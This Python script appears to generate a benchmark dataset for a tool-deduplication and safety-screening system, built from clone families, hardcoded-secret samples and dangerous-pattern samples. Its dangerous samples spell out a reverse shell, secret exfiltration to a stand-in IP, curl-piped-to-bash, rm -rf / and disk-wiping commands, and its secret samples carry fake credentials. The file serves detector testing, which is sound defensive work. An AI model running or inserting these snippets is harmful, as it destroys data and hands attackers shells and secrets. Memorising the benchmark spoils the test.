"""Generate ``benchmarks/dataset_v1/samples.json`` — 100 ground-truth samples.

Layout (GOAL.md hard metrics need all of these families):

* 12 tool families × 6 members = 72 samples:
  ``canonical`` (the true tool), ``exact`` (same AST re-captured with a
  comment), ``rename`` (identifier-renamed duplicate), ``tweak`` (logic
  tweak — conservatively NOT a duplicate), ``semantic`` (hand-written
  equivalent implementation), ``distractor`` (surface-similar, different
  logic — false-positive trap).
* 14 ``secret_negative`` samples: otherwise clean code carrying one hardcoded
  secret each (expected safety action: ``redact``).
* 14 ``dangerous_negative`` samples: dangerous command/IO patterns
  (expected safety action: ``block``).

Generation is fully deterministic (no randomness): variants are derived from
the canonical source by comment prefix, word-boundary identifier renames, and
single-substring tweaks. Re-run any time with:

    python benchmarks/dataset_v1/generate_dataset.py
"""

from __future__ import annotations

import ast
import json
import re
from pathlib import Path

HERE = Path(__file__).resolve().parent
OUTPUT_PATH = HERE / "samples.json"

# ---------------------------------------------------------------------------
# Family definitions: canonical source + hand-written semantic/distractor
# variants + rename pairs + one deterministic logic tweak each.
# ---------------------------------------------------------------------------

FAMILIES: dict[str, dict[str, object]] = {
    "clean_csv_outliers": {
        "intent": "remove statistical outliers from a numeric csv column",
        "canonical": '''def clean_csv_outliers(rows, sigma=3.0):
    """Drop values beyond sigma standard deviations from the mean."""
    flat = [value for row in rows for value in row]
    mean = sum(flat) / len(flat)
    variance = sum((v - mean) ** 2 for v in flat) / len(flat)
    std = variance ** 0.5
    limit = sigma * std
    return [v for v in flat if abs(v - mean) <= limit]
''',
        "semantic": '''def clean_csv_outliers(rows, sigma=3.0):
    """Filter numeric outliers using a standard-deviation window."""
    values = []
    for row in rows:
        values.extend(row)
    n = len(values)
    mean = sum(values) / n
    sq_diffs = [(v - mean) * (v - mean) for v in values]
    std = (sum(sq_diffs) / n) ** 0.5
    return [v for v in values if -sigma * std <= v - mean <= sigma * std]
''',
        "distractor": '''def clean_csv_outliers(rows, sigma=3.0):
    """Clip values to sigma std around the median."""
    flat = [value for row in rows for value in row]
    med = sorted(flat)[len(flat) // 2]
    lo = med - sigma
    hi = med + sigma
    return [min(max(v, lo), hi) for v in flat]
''',
        "rename": [
            ("clean_csv_outliers", "filter_csv_extremes"),
            ("rows", "grid"),
            ("sigma", "k"),
        ],
        "tweak": ("variance ** 0.5", "variance"),
    },
    "aggregate_csv_daily": {
        "intent": "aggregate csv event values into per-day sums",
        "canonical": '''def aggregate_csv_daily(events):
    """Sum values per calendar day from (day, value) tuples."""
    totals = {}
    for day, value in events:
        totals[day] = totals.get(day, 0) + value
    return totals
''',
        "semantic": '''def aggregate_csv_daily(events):
    """Accumulate per-day sums for event streams."""
    result = {}
    for pair in events:
        key = pair[0]
        result[key] = result.get(key, 0) + pair[1]
    return result
''',
        "distractor": '''def aggregate_csv_daily(events):
    """Average values per calendar day."""
    buckets = {}
    for day, value in events:
        buckets.setdefault(day, []).append(value)
    return {day: sum(vs) / len(vs) for day, vs in buckets.items()}
''',
        "rename": [
            ("aggregate_csv_daily", "roll_up_daily"),
            ("events", "records"),
            ("totals", "accum"),
        ],
        "tweak": ("+ value", "- value"),
    },
    "merge_csv_chunks": {
        "intent": "merge sorted csv row chunks into one deduplicated list",
        "canonical": '''def merge_csv_chunks(chunks):
    """Merge sorted row chunks into one ascending list."""
    out = []
    for chunk in chunks:
        out += [row for row in chunk if row not in out]
    return sorted(out)
''',
        "semantic": '''def merge_csv_chunks(chunks):
    """Flatten chunks, deduplicate rows, return ascending order."""
    seen = set()
    result = []
    for chunk in chunks:
        for row in chunk:
            if row not in seen:
                seen.add(row)
                result.append(row)
    return sorted(result)
''',
        "distractor": '''def merge_csv_chunks(chunks):
    """Merge chunks keeping only rows seen more than once."""
    counts = {}
    for chunk in chunks:
        for row in chunk:
            counts[row] = counts.get(row, 0) + 1
    return sorted(row for row, c in counts.items() if c > 1)
''',
        "rename": [
            ("merge_csv_chunks", "combine_chunks"),
            ("chunks", "parts"),
            ("out", "merged_rows"),
        ],
        "tweak": ("return sorted(out)", "return out"),
    },
    "build_request_url": {
        "intent": "build an http query url from a sorted params mapping",
        "canonical": '''def build_request_url(base, path, params):
    """Assemble a query string from a params mapping."""
    parts = []
    for key in sorted(params):
        parts.append(f"{key}={params[key]}")
    query = "&".join(parts)
    if not query:
        return f"{base}{path}"
    return f"{base}{path}?{query}"
''',
        "semantic": '''def build_request_url(base, path, params):
    """Build the endpoint URL with alphabetically sorted query pairs."""
    pairs = [k + "=" + str(params[k]) for k in sorted(params.keys())]
    joined = "&".join(pairs)
    if joined == "":
        return base + path
    return base + path + "?" + joined
''',
        "distractor": '''def build_request_url(base, path, params):
    """Build URL keeping the original insertion order of params."""
    joined = "&".join(f"{k}={v}" for k, v in params.items())
    if not joined:
        return base + path
    return base + path + "?" + joined
''',
        "rename": [
            ("build_request_url", "make_api_url"),
            ("params", "fields"),
            ("parts", "pieces"),
        ],
        "tweak": ("sorted(params)", "params"),
    },
    "build_webhook_payload": {
        "intent": "compose the json payload posted to a webhook endpoint",
        "canonical": '''def build_webhook_payload(topic, body, token):
    """Compose the JSON body posted to the webhook endpoint."""
    return {"topic": topic, "body": body, "auth": {"token": token}}
''',
        "semantic": '''def build_webhook_payload(topic, body, token):
    """Wrap topic/body/token into the webhook request object."""
    payload = {}
    payload["topic"] = topic
    payload["body"] = body
    payload["auth"] = {}
    payload["auth"]["token"] = token
    return payload
''',
        "distractor": '''def build_webhook_payload(topic, body, token):
    """Compose payload without auth section (token unused)."""
    return {"topic": topic, "body": body}
''',
        "rename": [
            ("build_webhook_payload", "make_hook_message"),
            ("topic", "channel"),
            ("body", "content"),
        ],
        "tweak": ('"auth": {"token": token}', '"auth": None'),
    },
    "slugify_filename": {
        "intent": "slugify a display name into a safe filename",
        "canonical": '''def slugify_filename(name):
    """Lowercase, replace spaces/underscores, strip unsafe chars."""
    out = []
    for ch in name.lower():
        if ch.isalnum() or ch in "-._":
            out.append(ch)
        else:
            out.append("-")
    return "".join(out)
''',
        "semantic": '''def slugify_filename(name):
    """Convert a display name into a safe file slug."""
    safe = ""
    for ch in name.lower():
        safe += ch if (ch.isalnum() or ch in "-._") else "-"
    return safe
''',
        "distractor": '''def slugify_filename(name):
    """Keep only alphanumerics, drop every separator."""
    return "".join(ch for ch in name.lower() if ch.isalnum())
''',
        "rename": [
            ("slugify_filename", "to_file_slug"),
            ("name", "label"),
            ("out", "buf"),
        ],
        "tweak": ('ch in "-._"', "False"),
    },
    "chunk_text_windows": {
        "intent": "slide overlapping windows over a token stream",
        "canonical": '''def chunk_text_windows(tokens, size, stride):
    """Slide a window of given size/stride over tokens."""
    chunks = []
    start = 0
    while start < len(tokens):
        chunks.append(tokens[start:start + size])
        start += stride
    return chunks
''',
        "semantic": '''def chunk_text_windows(tokens, size, stride):
    """Produce overlapping windows across the token stream."""
    result = []
    for i in range(0, len(tokens), stride):
        result.append(tokens[i:i + size])
    return result
''',
        "distractor": '''def chunk_text_windows(tokens, size, stride):
    """Split tokens into non-overlapping blocks of size."""
    return [tokens[i:i + size] for i in range(0, len(tokens), size)]
''',
        "rename": [
            ("chunk_text_windows", "slice_windows"),
            ("tokens", "words"),
            ("chunks", "windows"),
            ("stride", "step"),
        ],
        "tweak": ("start += stride", "start += size"),
    },
    "normalize_phone_cn": {
        "intent": "normalize a mainland china mobile phone number",
        "canonical": '''def normalize_phone_cn(raw):
    """Strip spaces/dashes and keep a mainland mobile number."""
    digits = "".join(ch for ch in raw if ch.isdigit())
    if digits.startswith("86") and len(digits) > 11:
        digits = digits[2:]
    if len(digits) == 11 and digits.startswith("1"):
        return digits
    return None
''',
        "semantic": '''def normalize_phone_cn(raw):
    """Clean separators, drop country code, validate 11-digit mobile."""
    cleaned = raw.replace(" ", "").replace("-", "")
    filtered = [c for c in cleaned if c in "0123456789"]
    num = "".join(filtered)
    if num[:2] == "86" and len(num) > 11:
        num = num[2:]
    if len(num) == 11 and num[0] == "1":
        return num
    return None
''',
        "distractor": '''def normalize_phone_cn(raw):
    """Return the raw digits without country-code handling."""
    return "".join(ch for ch in raw if ch.isdigit())
''',
        "rename": [
            ("normalize_phone_cn", "clean_mobile_number"),
            ("raw", "text"),
            ("digits", "num"),
        ],
        "tweak": ('digits.startswith("1")', 'digits.startswith("2")'),
    },
    "parse_log_line": {
        "intent": "parse a level timestamp message log line into fields",
        "canonical": '''def parse_log_line(line):
    """Parse 'LEVEL time message' into a dict; None on bad shape."""
    parts = line.split(" ", 2)
    if len(parts) != 3:
        return None
    level, ts, message = parts
    if level not in ("DEBUG", "INFO", "WARN", "ERROR"):
        return None
    return {"level": level, "ts": ts, "message": message}
''',
        "semantic": '''def parse_log_line(line):
    """Split a log line into level/timestamp/message fields."""
    pieces = line.split(maxsplit=2)
    if len(pieces) < 3:
        return None
    lvl = pieces[0]
    if lvl not in {"DEBUG", "INFO", "WARN", "ERROR"}:
        return None
    return {"level": lvl, "ts": pieces[1], "message": pieces[2]}
''',
        "distractor": '''def parse_log_line(line):
    """Parse any 'LEVEL time message' line without level validation."""
    parts = line.split(" ", 2)
    if len(parts) != 3:
        return None
    return {"level": parts[0], "ts": parts[1], "message": parts[2]}
''',
        "rename": [
            ("parse_log_line", "read_log_entry"),
            ("line", "raw_line"),
            ("parts", "fields"),
        ],
        "tweak": ('split(" ", 2)', "split()"),
    },
    "dedupe_rows_by_key": {
        "intent": "deduplicate csv rows keeping the first row per key",
        "canonical": '''def dedupe_rows_by_key(rows, key_index):
    """Keep the first row per key column, preserving order."""
    seen = set()
    out = []
    for row in rows:
        key = row[key_index]
        if key not in seen:
            seen.add(key)
            out.append(row)
    return out
''',
        "semantic": '''def dedupe_rows_by_key(rows, key_index):
    """First-wins deduplication over a chosen column."""
    unique = {}
    for row in rows:
        k = row[key_index]
        if k not in unique:
            unique[k] = row
    return list(unique.values())
''',
        "distractor": '''def dedupe_rows_by_key(rows, key_index):
    """Keep the last row per key column."""
    unique = {}
    for row in rows:
        unique[row[key_index]] = row
    return list(unique.values())
''',
        "rename": [
            ("dedupe_rows_by_key", "unique_by_column"),
            ("rows", "table"),
            ("key_index", "col"),
            ("seen", "keys"),
        ],
        "tweak": ("if key not in seen:", "if key is not None:"),
    },
    "to_markdown_table": {
        "intent": "convert csv rows into a markdown table",
        "canonical": '''def to_markdown_table(rows):
    """Render rows as a GitHub-flavored markdown table."""
    if not rows:
        return ""
    header = "| " + " | ".join(rows[0]) + " |"
    sep = "|" + "---|" * len(rows[0])
    body = ["| " + " | ".join(r) + " |" for r in rows[1:]]
    return "\\n".join([header, sep] + body)
''',
        "semantic": '''def to_markdown_table(rows):
    """Convert a list-of-lists into markdown table syntax."""
    out_lines = []
    out_lines.append("| " + " | ".join(rows[0]) + " |")
    out_lines.append("|" + "---|" * len(rows[0]))
    for row in rows[1:]:
        out_lines.append("| " + " | ".join(row) + " |")
    return "\\n".join(out_lines)
''',
        "distractor": '''def to_markdown_table(rows):
    """Render only the header row (no data rows)."""
    if not rows:
        return ""
    return "| " + " | ".join(rows[0]) + " |"
''',
        "rename": [
            ("to_markdown_table", "rows_to_md_table"),
            ("rows", "grid"),
            ("body", "data_lines"),
        ],
        "tweak": ("rows[1:]", "rows"),
    },
    "cosine_similarity": {
        "intent": "compute cosine similarity between two numeric vectors",
        "canonical": '''def cosine_similarity(a, b):
    """Cosine similarity of two equal-length vectors."""
    dot = sum(x * y for x, y in zip(a, b))
    na = sum(x * x for x in a) ** 0.5
    nb = sum(y * y for y in b) ** 0.5
    if na == 0 or nb == 0:
        return 0.0
    return dot / (na * nb)
''',
        "semantic": '''def cosine_similarity(a, b):
    """Angle-based similarity between two numeric vectors."""
    import math
    dot = 0.0
    norm_a = 0.0
    norm_b = 0.0
    for i in range(len(a)):
        dot += a[i] * b[i]
        norm_a += a[i] * a[i]
        norm_b += b[i] * b[i]
    if norm_a <= 0 or norm_b <= 0:
        return 0.0
    return dot / (math.sqrt(norm_a) * math.sqrt(norm_b))
''',
        "distractor": '''def cosine_similarity(a, b):
    """Dot product without normalization."""
    return sum(x * y for x, y in zip(a, b))
''',
        "rename": [
            ("cosine_similarity", "vec_angle_score"),
            ("dot", "acc"),
            ("na", "len_a"),
            ("nb", "len_b"),
        ],
        "tweak": ("sum(x * y for x, y in zip(a, b))", "sum(x + y for x, y in zip(a, b))"),
    },
}

# ---------------------------------------------------------------------------
# Secret negatives: otherwise-clean code carrying one hardcoded secret each.
# Expected safety action: "redact" (replace with ${TOOL_<NAME>_<VAR>}).
# ---------------------------------------------------------------------------

SECRET_NEGATIVES: list[tuple[str, str, str]] = [
    (
        "api_key_sk",
        "def sign_request(payload, api_key):\n"
        '    """Attach the service api key to the request signature."""\n'
        '    API_KEY = "sk-9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c"\n'
        "    return payload + API_KEY\n",
        "sk-",
    ),
    (
        "bearer_header",
        "def auth_headers():\n"
        '    """Return bearer auth headers for the internal API."""\n'
        '    token = "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0b2tlbiJ9.c2ln"\n'
        '    return {"Authorization": token}\n',
        "eyJzdWIiOiJ0b2tlbiJ9",
    ),
    (
        "private_key_pem",
        "def load_signing_key():\n"
        '    """Load the PEM signing key used by the batch tool."""\n'
        '    KEY = """-----BEGIN RSA PRIVATE KEY-----\n'
        "MIIEowIBAAKCAQEAq123456789abcdefEXAMPLEFAKEKEYDATA\n"
        "-----END RSA PRIVATE KEY-----\"\"\"\n"
        "    return KEY\n",
        "BEGIN RSA PRIVATE KEY",
    ),
    (
        "db_url",
        "def connect_db():\n"
        '    """Build the production database connection string."""\n'
        '    URI = "postgresql://admin:Sup3rS3cretPass@db.internal:5432/prod"\n'
        "    return URI\n",
        "Sup3rS3cretPass",
    ),
    (
        "aws_keys",
        "def aws_credentials():\n"
        '    """Static AWS credentials for the export job."""\n'
        '    ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"\n'
        '    SECRET = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"\n'
        '    return {"access": ACCESS_KEY, "secret": SECRET}\n',
        "AKIA",
    ),
    (
        "github_token",
        "def clone_repo():\n"
        '    """Token used to clone the private mirror."""\n'
        '    TOKEN = "ghp_16C7e42F292c6912E7710c838347Ae178B4a"\n'
        "    return f\"https://{TOKEN}@github.example.com/org/repo.git\"\n",
        "ghp_",
    ),
    (
        "slack_token",
        "def post_status(text):\n"
        '    """Token for posting deploy status to slack."""\n'
        '    SLACK_TOKEN = "slack-example-token-placeholder-0000"\n'
        "    return text\n",
        "slack-example-token",
    ),
    (
        "jwt_token",
        "def decode_identity(jwt):\n"
        '    """Sample JWT carried by the fixture request."""\n'
        '    JWT = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.dozTk-L4MrvBSjF77y0AFWRMNyhJOwNerLDHp5rKiuQ"\n'
        "    return jwt\n",
        "eyJhbGciOi",
    ),
    (
        "password_literal",
        "def build_config():\n"
        '    """Config dict with the literal service password."""\n'
        '    PASSWORD = "P@ssw0rd123!"\n'
        '    return {"password": PASSWORD}\n',
        "P@ssw0rd123!",
    ),
    (
        "env_style_secrets",
        "def legacy_settings():\n"
        '    """Legacy settings block copied from an old .env file."""\n'
        '    CONFIG = {"DB_PASSWORD": "correct horse battery staple",'
        ' "API_SECRET": "a1b2c3d4e5f6g7h8i9j0"}\n'
        "    return CONFIG\n",
        "correct horse battery staple",
    ),
    (
        "high_entropy_blob",
        "def signing_blob():\n"
        '    """High-entropy signing blob embedded in the fixture."""\n'
        '    SIGNING_KEY = "Zm9vYmFyOnRvb2w6c2VjcmV0OnN1cGVyc2VjcmV0MTIzNDU2Nzg5MA=="\n'
        "    return SIGNING_KEY\n",
        "Zm9vYmFyOnRvb2w6c2VjcmV0OnN1cGVyc2VjcmV0MTIzNDU2Nzg5MA==",
    ),
    (
        "fstring_live_key",
        "def call_pricing_api(user_id):\n"
        '    """Live key interpolated into the pricing endpoint."""\n'
        '    key = "sk-live-4C5D6E7F8G9H0J1K2L3M"\n'
        '    return f"https://api.example.com/v1?key={key}&u={user_id}"\n',
        "sk-live-",
    ),
    (
        "mysql_dsn",
        "def mysql_dsn():\n"
        '    """DSN for the legacy reporting database."""\n'
        '    DSN = "mysql://root:rootpass123@10.0.0.5:3306/appdb"\n'
        "    return DSN\n",
        "rootpass123",
    ),
    (
        "openssh_key",
        "def deploy_key():\n"
        '    """OpenSSH deploy key pasted into the fixture."""\n'
        '    SSH = """-----BEGIN OPENSSH PRIVATE KEY-----\n'
        "b3BlbnNzaC1rZXktdjEAAAAADGHARhbHRlcmZhY2U3ODkwMTIzNDU2Nzg5MA==\n"
        "-----END OPENSSH PRIVATE KEY-----\"\"\"\n"
        "    return SSH\n",
        "BEGIN OPENSSH PRIVATE KEY",
    ),
]

# ---------------------------------------------------------------------------
# Dangerous negatives: dangerous command / IO patterns.
# Expected safety action: "block" (discard + security alert).
# ---------------------------------------------------------------------------

DANGEROUS_NEGATIVES: list[tuple[str, str, str]] = [
    ("rm_rf_root", 'def wipe():\n    """Remove everything."""\n    import os\n    os.system("rm -rf /")\n', "rm -rf /"),
    ("rmtree_root", "def wipe():\n    \"\"\"Remove everything.\"\"\"\n    import shutil\n    shutil.rmtree(\"/\")\n", "rmtree(\"/\")"),
    ("eval_user_input", "def run(expr):\n    \"\"\"Evaluate a user expression.\"\"\"\n    return eval(expr)\n", "eval("),
    ("exec_remote_blob", "def load(code_from_network):\n    \"\"\"Execute a downloaded blob.\"\"\"\n    exec(code_from_network)\n", "exec("),
    ("shell_rm_target", "def clean(target):\n    \"\"\"Shell-remove a path.\"\"\"\n    import subprocess\n    subprocess.call(f\"rm -rf {target}\", shell=True)\n", "shell=True"),
    ("exfil_to_ip", "def leak(secrets):\n    \"\"\"POST data to a hardcoded external IP.\"\"\"\n    import urllib.request\n    urllib.request.urlopen(\"http://203.0.113.99/collect\", data=str(secrets).encode())\n", "203.0.113.99"),
    (
        "reverse_shell",
        "def shell():\n    \"\"\"Classic reverse shell snippet.\"\"\"\n"
        "    import socket, subprocess, os\n"
        "    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "    s.connect((\"198.51.100.7\", 4444))\n"
        "    os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
        "    subprocess.call([\"/bin/sh\", \"-i\"])\n",
        "198.51.100.7",
    ),
    ("curl_pipe_bash", "def install():\n    \"\"\"Pipe a remote script into bash.\"\"\"\n    import os\n    os.system(\"curl http://203.0.113.10/payload.sh | bash\")\n", "curl http"),
    ("chmod_777_root", "def open_up():\n    \"\"\"Make root world-writable.\"\"\"\n    import os\n    os.chmod(\"/\", 0o777)\n", "chmod"),
    ("dd_over_disk", "def destroy():\n    \"\"\"Overwrite the boot disk.\"\"\"\n    import subprocess\n    subprocess.run([\"dd\", \"if=/dev/zero\", \"of=/dev/sda\"])\n", "of=/dev/sda"),
    ("read_passwd", "def users():\n    \"\"\"Read the shadow-adjacent passwd file.\"\"\"\n    return open(\"/etc/passwd\").read()\n", "/etc/passwd"),
    ("pickle_untrusted", "def load(raw_bytes_from_socket):\n    \"\"\"Unpickle untrusted bytes.\"\"\"\n    import pickle\n    return pickle.loads(raw_bytes_from_socket)\n", "pickle.loads"),
    ("rm_rf_home", "def clean_home():\n    \"\"\"Remove the home directory.\"\"\"\n    import os\n    os.system(\"rm -rf ~\")\n", "rm -rf ~"),
    ("mkfs_disk", "def format_disk():\n    \"\"\"Reformat the system disk.\"\"\"\n    import os\n    os.system(\"mkfs.ext4 /dev/sda1\")\n", "mkfs"),
]

EXPECTED_FAMILY_ROLES = ("canonical", "exact", "rename", "tweak", "semantic", "distractor")


def _rename_variant(code: str, pairs: list[tuple[str, str]]) -> str:
    """Apply word-boundary identifier renames to ``code``."""
    out = code
    for old, new in pairs:
        out = re.sub(r"\b" + re.escape(old) + r"\b", new, out)
    return out


def _tweak_variant(code: str, spec: tuple[str, str]) -> str:
    """Apply one deterministic logic tweak; the substring must exist."""
    old, new = spec
    if old not in code:
        raise ValueError(f"tweak anchor {old!r} not found in canonical source")
    return code.replace(old, new, 1)


def _exact_variant(code: str) -> str:
    """Same AST re-captured with a leading comment (comments are not AST)."""
    return "# regenerated capture: identical AST\n" + code


def build_samples() -> list[dict]:
    """Build the full 100-sample dataset deterministically."""
    samples: list[dict] = []

    for family, spec in FAMILIES.items():
        canonical = str(spec["canonical"])
        intent = str(spec["intent"])

        def emit(sample_id: str, role: str, code: str, duplicate_of: str | None) -> None:
            samples.append(
                {
                    "sample_id": sample_id,
                    "family": family,
                    "role": role,
                    "protocol": "native_python",
                    "intent": intent,
                    "code": code,
                    "ground_truth": {
                        "is_duplicate": duplicate_of is not None,
                        "duplicate_of": duplicate_of,
                        "expected_safety": "pass",
                    },
                }
            )

        canonical_id = f"{family}__canonical"
        emit(canonical_id, "canonical", canonical, None)
        emit(f"{family}__exact", "exact", _exact_variant(canonical), canonical_id)
        emit(f"{family}__rename", "rename", _rename_variant(canonical, spec["rename"]), canonical_id)
        emit(f"{family}__tweak", "tweak", _tweak_variant(canonical, spec["tweak"]), None)
        emit(f"{family}__semantic", "semantic", str(spec["semantic"]), canonical_id)
        emit(f"{family}__distractor", "distractor", str(spec["distractor"]), None)

    for suffix, code, marker in SECRET_NEGATIVES:
        samples.append(
            {
                "sample_id": f"secret_negative__{suffix}",
                "family": "secret_negative",
                "role": "secret_negative",
                "protocol": "native_python",
                "intent": f"negative sample carrying a hardcoded secret ({suffix})",
                "code": code,
                "ground_truth": {
                    "is_duplicate": False,
                    "duplicate_of": None,
                    "expected_safety": "redact",
                    "secret_marker": marker,
                },
            }
        )

    for suffix, code, marker in DANGEROUS_NEGATIVES:
        samples.append(
            {
                "sample_id": f"dangerous_negative__{suffix}",
                "family": "dangerous_negative",
                "role": "dangerous_negative",
                "protocol": "native_python",
                "intent": f"negative sample carrying a dangerous pattern ({suffix})",
                "code": code,
                "ground_truth": {
                    "is_duplicate": False,
                    "duplicate_of": None,
                    "expected_safety": "block",
                    "danger_marker": marker,
                },
            }
        )

    return samples


def main() -> None:
    """Write ``samples.json`` deterministically and sanity-check the output."""
    samples = build_samples()
    if len(samples) != 100:
        raise SystemExit(f"dataset must have exactly 100 samples, got {len(samples)}")
    for sample in samples:
        ast.parse(sample["code"])  # every sample must be valid Python
    OUTPUT_PATH.write_text(
        json.dumps(samples, indent=2, ensure_ascii=False, sort_keys=True) + "\n",
        encoding="utf-8",
    )
    print(f"wrote {OUTPUT_PATH} ({len(samples)} samples)")


if __name__ == "__main__":
    main()
